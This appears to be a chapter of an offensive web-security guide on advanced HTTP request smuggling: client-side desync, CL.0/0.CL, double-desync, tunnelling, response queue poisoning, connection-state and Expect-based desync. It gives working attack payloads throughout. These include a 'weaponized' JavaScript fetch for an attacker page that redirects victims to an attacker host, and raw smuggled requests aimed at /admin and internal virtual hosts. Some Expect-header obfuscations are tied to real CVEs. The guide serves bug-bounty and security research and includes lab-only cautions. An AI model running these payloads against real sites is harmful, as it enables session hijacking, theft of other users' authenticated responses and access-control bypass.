# Advanced Desync: CSD, 0.CL, RQP, Tunnelling, Connection-State, Expect

The classic CL.TE/TE.CL model needs a shared back-end connection and byte-exact requests.
The techniques here extend desync to cases where that doesn't hold — the victim's own
browser, zero-length front-ends, response-queue manipulation, connection-scoped trust, and
the `Expect` header. Foundations:
[Browser-Powered Desync](https://portswigger.net/research/browser-powered-desync-attacks) (2022),
[HTTP/2: The Sequel](https://portswigger.net/research/http2) (2021, RQP + tunnelling),
[HTTP/1.1 Must Die](https://portswigger.net/research/http1-must-die) (2025, 0.CL/Expect).

---

## 1. Client-side desync (CSD)

The breakthrough of 2022: a desync that needs **no back-end connection reuse** and **no
special tooling** — just a malicious web page. The *victim's browser* sends a request whose
body the server ignores (a CL.0-style endpoint), poisoning the browser's own connection
pool; the browser's next request to that origin gets the smuggled prefix.

**Prerequisite:** an endpoint where the server ignores the request body (static files,
redirects, some error paths) yet keeps the connection open — i.e. a **CL.0** primitive
reachable by a browser `fetch`.

**Weaponized from an attacker page:**
```html
<script>
fetch('https://‹TARGET›/', {
  method:'POST',
  // body becomes the smuggled prefix on the poisoned connection
  body:'GET /redirect?url=https://‹YOUR-HOST›/ HTTP/1.1\r\nHost: ‹TARGET›\r\nFoo: ',
  mode:'no-cors',
  credentials:'include'
}).then(()=> location='https://‹TARGET›/'); // victim's navigation absorbs the prefix
</script>
```
Impacts: redirect the victim to attacker JS (stored client-side compromise), capture their
request, or chain to XSS. ⚑ CSD is the reason request smuggling is exploitable even on
HTTP/2-fronted sites that *don't* reuse upstream connections. Affected real systems
included Amazon, AWS ALB, Akamai, Apache (CVE-2022-22720), Cisco ASA WebVPN
(CVE-2022-20713).

---

## 2. Pause-based desync

Instead of relying on how a server *ends* a request, exploit how it handles a **paused**
one. Send the header block, pause before the body, and target a server that:
- forwards or acts on the partial request before the body arrives, or
- applies a read timeout that splits the message differently than its peer.

This unlocks CL.0 / 0.CL on streaming proxies that normal "send it all at once" timing
misses. In Turbo Intruder, control the pause with the engine's gate / `Connection:
keep-alive` and explicit socket writes; in Burp, use the single-connection group with a
crafted partial. ⚑ Pause-based is also how some **0.CL deadlocks** are broken without a
full early-response gadget.

---

## 3. CL.0 and 0.CL (the zero-length family)

### CL.0 — front-end uses Content-Length, back-end uses zero
The BE ignores the body entirely, so your body is the next request. No `Transfer-Encoding`
anywhere → it sails past TE-focused WAFs. Target endpoints the BE won't read a body for:
static assets, redirects, `OPTIONS`, error pages.
```
POST /assets/logo.png HTTP/1.1
Host: ‹TARGET›
Content-Length: 34

GET /admin HTTP/1.1
X-Ignore: x
```
[CL.0 lab](https://portswigger.net/web-security/request-smuggling/browser/cl-0). ⚑ If the
FE rejects a body on `GET`, switch the outer method to `POST`/`OPTIONS`.

### 0.CL — front-end uses zero, back-end uses Content-Length
The inverse, and harder: the FE forwards *no* body (treats the request as complete at the
headers) while the BE waits for a `Content-Length` body → **deadlock** (FE waiting to
forward nothing, BE waiting for bytes) → the connection just times out. You need to break
the deadlock with an **early-response gadget** (below) and then convert to CL.0.

**0.CL probe** — nest a second request-line in the header block and watch the redirect/
timeout:
```
POST / HTTP/1.1
Host: ‹TARGET›
Content-Length: 23

GET /hopeful HTTP/1.1
X: X
```
A timeout that a plain request doesn't cause is the 0.CL signal.

---

## 4. Early-response gadgets (breaking the 0.CL deadlock)

A gadget is any path that makes the BE **respond before it reads the body**, freeing the
socket so the CL body can be parsed as the next request. Known gadgets (2025 research):
- **IIS reserved device names:** `/con`, `/nul`, `/aux`, `/prn`, `/com1`… trigger an
  immediate response.
  ```
  POST /con HTTP/1.1
  Host: ‹IIS-TARGET›
  Content-Length: ‹n›

  GET /smuggled HTTP/1.1
  ```
- **Server-level redirects:** a path that 301/302s before body read (trailing-slash
  redirects, canonical-host redirects).
- **Oversized-URL / malformed-request errors** that respond early.

⚑ Apache was *not* found exploitable this way in the 2025 work; gadget availability is
server-specific — enumerate.

---

## 5. Double-desync (0.CL → CL.0)

The 2025 method to weaponize a 0.CL that only deadlocks:
1. **Request #1** performs a 0.CL desync (with an early-response gadget) that **poisons the
   connection** — leaving the BE's parser in a shifted state.
2. **Request #2**, now on the poisoned connection, is parsed as a **CL.0** and injects your
   malicious prefix.
3. The prefix attaches to the **next real request** on that connection.

Key trick: front-ends append their own headers at the **end** of the header block, so
place your smuggled request *before* those appended headers — then you don't need their
exact byte length. Turbo Intruder's `0cl-find-offset.py` (shipped with HTTP Request
Smuggler v3.0) finds the injected-header length when you do need it. ⚑ Those lengths can
vary per client, which complicates triage — document the exact client you used. Lab: "0.CL
Request Smuggling".

---

## 6. Request tunnelling (desync-powered)

When there is **no** connection reuse, you can't poison other users — but you can still
smuggle a second request and **read its own response yourself**. The FE forwards your
attack request; the tunnelled second request reaches the BE and its response comes back to
you, bypassing FE path/auth controls.
```
POST / HTTP/1.1
Host: ‹TARGET›
Content-Length: ‹n›
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
Host: ‹TARGET›

```
⚑ Tunnelling is the thing PortSwigger warns "is often mistaken for a false positive" — the
second response may look like noise. Distinguish it with a uniquely-identifiable nested
request (odd path, unique header) and look for *its* response. h2c smuggling (`04` §8) is a
tunnelling-only primitive too.

---

## 7. Response queue poisoning (RQP)

The highest-collateral server-side class. Smuggle a **complete, self-contained** extra
request. Now the BE has produced *one more response than the FE expects*, so the response
queue is shifted: every subsequent user receives the response to the *previous* request.
Victims get each other's authenticated pages; you collect responses that aren't yours.

Mechanics:
1. Desync such that the BE sees **two** requests where the FE forwarded one.
2. The extra response sits at the head of the queue.
3. The next legitimate user's request gets the *queued* (wrong) response; their real
   response queues for the user after them — and so on until the connection closes.

⚑ **Live-target safety:** RQP literally hands you strangers' authenticated responses and
corrupts their sessions. Confirm it only in a lab or strictly between **your own** PoC
accounts; never let it run against real users. Report the *capability* with a safe demo.
GitLab 2025 (obfuscated Expect → RQP) is a documented real case (~27k requests, $7k).

---

## 8. Connection-state attacks (first-request routing / validation)

Some front-ends make a decision **once per connection** — on the first request — and then
reuse the connection for later requests without re-checking:

- **First-request routing:** the FE routes the whole connection to the back-end chosen by
  the *first* request's `Host`/SNI. Send a benign first request to an allowed vhost, then
  smuggle to an internal vhost on the same connection.
  ```
  GET / HTTP/1.1
  Host: ‹ALLOWED-PUBLIC-VHOST›

  GET /admin HTTP/1.1
  Host: ‹INTERNAL-ADMIN-VHOST›
  ```
- **First-request validation:** auth/WAF/TLS-client checks applied only to request #1;
  subsequent pipelined requests inherit the "trusted" state.

Find it with HTTP Request Smuggler's **connection-state probe**. ⚑ This needs no CL/TE
discrepancy at all — just pipelining on a connection whose trust is set once.

---

## 9. Expect-based desync

`Expect: 100-continue` tells the server "I'll send the body only after you reply `100
Continue`." That splits a request into **header phase** and **body phase**, and proxies
handle the interim/non-100 reply inconsistently — a rich 2025 desync source
([HTTP/1.1 Must Die](https://portswigger.net/research/http1-must-die)).

**Vanilla Expect → 0.CL** (T-Mobile staging, $12k): the FE mishandles the BE's non-100
reply and forwards no body while the BE expects one.
```
POST / HTTP/1.1
Host: ‹TARGET›
Content-Length: ‹n›
Expect: 100-continue

GET /admin HTTP/1.1
Host: ‹TARGET›
```

**Obfuscated Expect → 0.CL** (GitLab, led to RQP, $7k): a garbled value slips past the FE
but still triggers the body-phase split downstream.
```
Expect: y 100-continue
```

**Vanilla Expect → CL.0** (Netlify CDN): cross-site response hijacking (out of scope, no
bounty, but a real primitive).

**Obfuscated Expect → CL.0** (Akamai CDN — **CVE-2025-32094**, ~$221k across 74 bounties):
```
Expect:[TAB]100-continue
```

**Bonus — response-header-removal bypass:** the extra `100 Continue` response creates a
**second header block**, letting sensitive BE headers leak past a FE that only strips the
first block (Netlify called this "by design"). Also caused HEAD-related upstream deadlocks
and memory-disclosure fragments.

⚑ Expect obfuscations often rely on **bare-LF** line endings (`07` matrix) — HTTP Request
Smuggler and a patched Turbo Intruder HTTP client are needed to send them correctly.

---

## 10. Picking an advanced class

| Situation | Reach for |
|-----------|-----------|
| No upstream connection reuse, want browser-only exploit | **Client-side desync** (§1) |
| No reuse, want BE's response to a blocked request | **Request tunnelling** (§6), **h2c** (`04`) |
| CL.0 works but you want zero TE for WAF | **CL.0** (§3) |
| 0.CL deadlocks | **Early-response gadget** (§4) + **double-desync** (§5) |
| Shared connection, want victims' responses (lab) | **Response queue poisoning** (§7) |
| FE trusts the first request only | **Connection-state** (§8) |
| Proxy mishandles `Expect` | **Expect-based** (§9) |

> Next: `06-exploitation.md` to turn any of these into reportable impact — safely.
